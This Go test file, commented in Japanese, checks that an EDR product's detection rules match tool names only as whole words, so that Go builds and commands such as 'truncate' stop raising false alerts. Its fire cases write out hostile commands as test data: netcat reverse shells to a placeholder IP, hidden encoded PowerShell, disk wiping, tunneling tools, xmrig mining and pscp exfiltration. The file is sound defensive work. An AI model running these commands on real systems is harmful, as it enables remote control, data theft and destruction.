package detection

import (
	"context"
	"strings"
	"testing"

	detectionrules "github.com/edr-platform/server/internal/detection/rules"
)

// 道具の名前は、語として現れたときだけ数える。
//
// 実測 (2026-12-25、検証 EC2): `test -e /usr/bin/truncate`（tru**ncat**e）や Go の
// コンパイル（cano**nmap**.go、lib**rar**y、乱数のビルド ID の中の frpc・xmrig）で
// 鳴っていた。対象のルールで open のアラートが 1,000 件を超えていた。
//
// 同じ本文を server-api と server-detect が別の実装で評価するので、両方で確かめる。
// 前に鳴っていた本物の使い方は、すべて鳴り続けること。

const (
	goCompile = "/usr/local/go/pkg/tool/linux_amd64/compile"
	goLink    = "/usr/local/go/pkg/tool/linux_amd64/link"
	psExe     = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	goArgs    = " -o /tmp/go-build1/b1/_pkg_.a -trimpath /tmp/go-build1/b1=> -p "
)

type toolCase struct{ image, cmd string }

var toolnameCases = map[string]struct{ fire, quiet []toolCase }{
	"Netcat Reverse Shell or Relay (DB)": {
		fire: []toolCase{
			{"/usr/bin/ncat", "ncat 10.0.0.1 443 -e /bin/sh"}, {"/bin/sh", "sh -c /tmp/ncat -l 4444"},
			{`C:\t\ncat.exe`, `C:\t\ncat.exe 10.0.0.1 443`}, {"/usr/bin/nc.traditional", "nc.traditional -e /bin/sh h 1"},
			{"/usr/bin/nc", "nc -lvp 4444"}, {"/usr/bin/nc", "/usr/bin/nc -e /bin/sh h 1"}, {"/bin/bash", `bash -c "nc -lp 1"`},
		},
		quiet: []toolCase{
			{"/usr/bin/test", "test -e /usr/bin/truncate"}, {"/usr/bin/truncate", "truncate -s 0 /tmp/x"},
			{"/usr/bin/rsync", "rsync -a -e ssh src host:/dst"},
		},
	},
	"Network Service Scanning (DB)": {
		fire: []toolCase{
			{"/usr/bin/nmap", "nmap -sS 10.0.0.0/24"}, {"/bin/bash", `bash -c "/opt/nmap -p- h"`}, {`C:\nmap.exe`, `"C:\nmap.exe" h`},
			{"/usr/bin/masscan", "masscan 10.0.0.0/8 -p80"}, {"/usr/bin/nc", "nc -zv h 1-1024"}, {"/usr/bin/nc", "nc -w 1 -z h 22"},
			{"/bin/nc.traditional", "/bin/nc.traditional -zv 10.0.0.1 1-1024"}, {"/bin/nc.openbsd", "/bin/nc.openbsd -z 10.0.0.1 22"},
		},
		quiet: []toolCase{
			{goCompile, goCompile + goArgs + "unique -buildid l1875COl_X24af2QbBB7/l1875COl_X24af2QbBB7 -pack /usr/local/go/src/unique/canonmap.go"},
			{"/usr/bin/rsync", "rsync -z src dst"},
		},
	},
	"Network Service Scanning (Linux)": {
		fire: []toolCase{{"/usr/bin/nmap", "nmap h"}, {"/usr/bin/nc", "nc -z h 22"}, {"/usr/bin/ncat", "ncat -vz h 22"}, {"/bin/nc.traditional", "/bin/nc.traditional -zv 10.0.0.1 1-1024"}, {"/bin/nc.openbsd", "/bin/nc.openbsd -z 10.0.0.1 22"}},
		quiet: []toolCase{
			{goCompile, goCompile + goArgs + "google.golang.org/grpc/internal/grpcutil -buildid fu-zc3SD/fu-zc3SD -nolocalimports -pack /go/encode.go"},
		},
	},
	"Data Staged in Password-Protected Archive (DB)": {
		fire: []toolCase{
			{"/usr/bin/rar", "rar a -hpS3 out.rar /home"}, {"/usr/bin/7z", "7z a -pS3 out.7z /home"},
			{`C:\Program Files\WinRAR\WinRAR.exe`, `"C:\Program Files\WinRAR\WinRAR.exe" a -hpS3 o C:\x`}, {"/usr/bin/7za", "/usr/bin/7za a -pS3 o /etc"},
		},
		quiet: []toolCase{{goCompile, goCompile + goArgs + "reflect -buildid Ct6ekHDtGZ_0t7zTm9NX/Ct6ekHDtGZ_0t7zTm9NX -pack /src/library.go"}},
	},
	// " -w 1 " は PowerShell では隠しウィンドウ、nc や ping では待ち時間。
	"Hidden Window Execution (DB)": {
		fire: []toolCase{
			{psExe, "powershell -w 1 -enc SQBFAFgA"}, {psExe, `"C:\x\PoWeRsHeLl.exe" -nop -w 1 -c calc`},
			{psExe, "renamed -w 1 -enc SQBFAFgA"}, {`C:\Program Files\PowerShell\7\pwsh.exe`, "p -w 1 -c calc"},
			{`C:\Windows\System32\cmd.exe`, "cmd /c powershell -w 1 -c calc"}, {"/usr/bin/pwsh", "x -w 1 -c calc"},
			{psExe, "powershell -w hidden -enc SQBFAFgA"}, {psExe, "powershell -WindowStyle Hidden -File p.ps1"},
			{`C:\t\a.exe`, "a.exe -windowstyle 1 -enc SQBFAFgA"}, {`C:\t\a.exe`, "a.exe -w hidden -enc SQBFAFgA"},
		},
		quiet: []toolCase{
			{"/usr/bin/nc", "nc -z -w 1 127.0.0.1 9"}, {"/usr/bin/ping", "ping -c 1 -w 1 10.0.0.1"},
			{`C:\Windows\System32\PING.EXE`, "ping -n 1 -w 1 10.0.0.1"}, {psExe, "powershell -c Get-Date"},
		},
	},
	"Security Software Discovery (DB)":    secSoftwareCases,
	"Security Software Discovery (Linux)": secSoftwareCases,
	"Compile After Delivery (DB)": {
		fire: []toolCase{
			{"/usr/bin/gcc", "gcc /tmp/x.c -o /tmp/x"}, {"/usr/bin/x86_64-linux-gnu-gcc-12", "x86_64-linux-gnu-gcc-12 /dev/shm/a.c"},
			{"/usr/bin/g++", "g++ /var/tmp/x.cc"}, {"/usr/bin/clang++", "/usr/bin/clang++ /tmp/x.cc"},
			{"/usr/libexec/gcc/x86_64-redhat-linux/11/cc1", "/usr/libexec/gcc/x86_64-redhat-linux/11/cc1 -quiet /tmp/x.c"},
		},
		quiet: []toolCase{{goLink, goLink + " -o /tmp/go-build1/b1/exe/a.out -buildmode=exe -extld=gcc /root/.cache/go-build/a3/a3-d"}},
	},
	"Data Destruction via Wiping Utility (DB)": {
		fire: []toolCase{
			{`C:\Windows\System32\cipher.exe`, `cipher /w:C:\`}, {`C:\Windows\System32\cipher.exe`, `"C:\Windows\System32\cipher.exe" /W:C`},
			{"sdelete64.exe", "sdelete64.exe -z c:"}, {"/usr/bin/shred", "shred -u /etc/x"},
		},
		quiet: []toolCase{
			{goCompile, goCompile + goArgs + "net/http/internal/http2 -buildid WrqVi3rG/WrqVi3rG -pack /src/http2/ciphers.go /src/http2/write.go"},
			{goCompile, goCompile + goArgs + "crypto/cipher -pack /workspace/x.go"},
		},
	},
	"Protocol Tunneling Tool Execution (DB)": {
		fire: []toolCase{
			{"/tmp/frpc", "/tmp/frpc -c x.ini"}, {"/opt/frps", "./frps_linux -p 7000"}, {"/usr/bin/ngrok", "ngrok tcp 22"},
			{"/tmp/chisel", "./chisel client h R:socks"}, {"plink.exe", "plink.exe -R 1:h:2 u@h"},
		},
		quiet: []toolCase{{goCompile, goCompile + goArgs + "google.golang.org/grpc/internal/pretty -buildid duEhUfqf4od3fRpctR6A/duEhUfqf4od3fRpctR6A"}},
	},
	"Cryptocurrency Mining (DB)": {
		fire:  []toolCase{{"/tmp/xmrig", "/tmp/xmrig -o p:3333"}, {"/tmp/x", "./xmrig-6.21 --threads 4"}, {"/tmp/a", "./a -o stratum+tcp://p:1"}},
		quiet: []toolCase{{goCompile, goCompile + goArgs + "google.golang.org/grpc/internal/syscall -buildid 2nxmRIgGKobhrfLCP881/2nxmRIgGKobhrfLCP881"}},
	},
	"FTP TFTP Exfiltration Channel (DB)": {
		fire:  []toolCase{{"pscp.exe", "pscp -pw x a.zip u@h:/"}, {`C:\t\pscp.exe`, `C:\t\pscp.exe -pw x a u@h:/`}, {"ftp.exe", "ftp -s:c.txt h"}},
		quiet: []toolCase{{goCompile, goCompile + goArgs + "x/internal/resource -buildid zR6Oz6yg4_UXLNQ5pSCp/zR6Oz6yg4_UXLNQ5pSCp -goversion go1.27.4"}},
	},
}

var secSoftwareCases = struct{ fire, quiet []toolCase }{
	fire: []toolCase{
		{"/usr/bin/pgrep", "pgrep -f falcon-sensor"}, {"/usr/bin/ls", "ls /var/ossec"}, {"/tmp/compile", "/tmp/compile wazuh"},
	},
	quiet: []toolCase{{goCompile, goCompile + goArgs + "x/internal/sync -pack /build/server/internal/sync/wazuh.go"}},
}

func TestToolNamesMatchAsWords(t *testing.T) {
	for name, cases := range toolnameCases {
		content := ""
		if strings.HasSuffix(name, "(Linux)") {
			for _, c := range builtinSigmaRules {
				if strings.Contains(c, "title: "+name+"\n") {
					content = c
				}
			}
			if content == "" {
				t.Fatalf("組み込みルール %q がありません", name)
			}
		} else {
			content = rulepackRuleContent(t, name)
		}

		api := NewSigmaEvaluator()
		if err := api.LoadRule(content); err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		detect := detectionrules.NewRuleEngine()
		detect.LoadRules([]*detectionrules.DetectionRule{{ID: "r", Name: name, Type: "sigma", Enabled: true, Severity: 5, Content: content}})

		check := func(c toolCase, want bool) {
			ev := map[string]interface{}{
				"type": "process", "action": "create", "platform": "linux", "agent_id": "a",
				"image_path": c.image, "command_line": c.cmd,
			}
			m, err := detect.Evaluate(context.Background(), ev)
			if err != nil {
				t.Fatalf("%s: %v", name, err)
			}
			if got := len(m) > 0; got != want {
				t.Errorf("%s（server-detect）: 鳴った=%v 期待=%v: %s", name, got, want, c.cmd)
			}
			addPipelineSigmaAliases(ev)
			if got := len(api.EvaluateEvent(ev)) > 0; got != want {
				t.Errorf("%s（server-api）: 鳴った=%v 期待=%v: %s", name, got, want, c.cmd)
			}
		}
		for _, c := range cases.fire {
			check(c, true)
		}
		for _, c := range cases.quiet {
			check(c, false)
		}
	}
}
